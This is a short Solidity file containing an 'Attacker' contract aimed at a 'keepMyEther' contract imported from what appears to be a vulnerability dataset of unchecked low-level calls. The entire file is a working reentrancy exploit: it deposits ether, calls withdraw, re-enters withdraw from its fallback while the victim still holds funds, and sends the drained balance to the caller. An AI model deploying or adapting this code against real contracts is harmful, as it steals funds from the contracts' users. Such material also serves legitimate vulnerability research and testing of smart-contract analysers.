pragma solidity ^0.4.24;

import "../dataset/unchecked_low_level_calls/0xb7c5c5aa4d42967efe906e1b66cb8df9cebf04f7.sol";

contract Attacker {
    keepMyEther public victim;
    uint256 public deposited;

    constructor(address _victim) public {
        victim = keepMyEther(_victim);
    }

    function deposit() public payable {
        deposited = msg.value;
        address(victim).call.value(msg.value)();
    }

    function attack() public {
        victim.withdraw();
    }

    function () payable public {
        if (address(victim).balance >= deposited && deposited > 0) {
            victim.withdraw();
        }
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }
}
